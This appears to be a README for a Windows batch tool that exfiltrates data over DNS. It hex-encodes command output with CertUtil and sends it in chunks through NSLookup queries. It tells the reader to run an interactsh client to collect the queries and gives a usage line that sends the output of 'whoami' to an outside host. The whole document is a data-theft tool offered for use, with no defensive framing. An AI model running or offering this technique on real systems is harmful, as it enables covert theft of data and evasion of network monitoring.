# DNS Exfiltrator via Hex

Exfiltrate data with DNS queries in Hex. Based on CertUtil and NSLookup.

Command output will be encoded in Hex with CertUtil and exfiltrated in chunks up to 63 characters per query with NSLookup.

## How to Run

Download, unpack, give necessary permissions, and run the latest [interact.sh](https://github.com/projectdiscovery/interactsh/releases) client.

```fundamental
chmod +x interactsh-client

./interactsh-client -dns-only -json -o interactsh.json
```

Open the Command Prompt where you saved the batch script and run the following command:

```fundamental
dns-exfil-hex.bat xyz.oast.online whoami
```
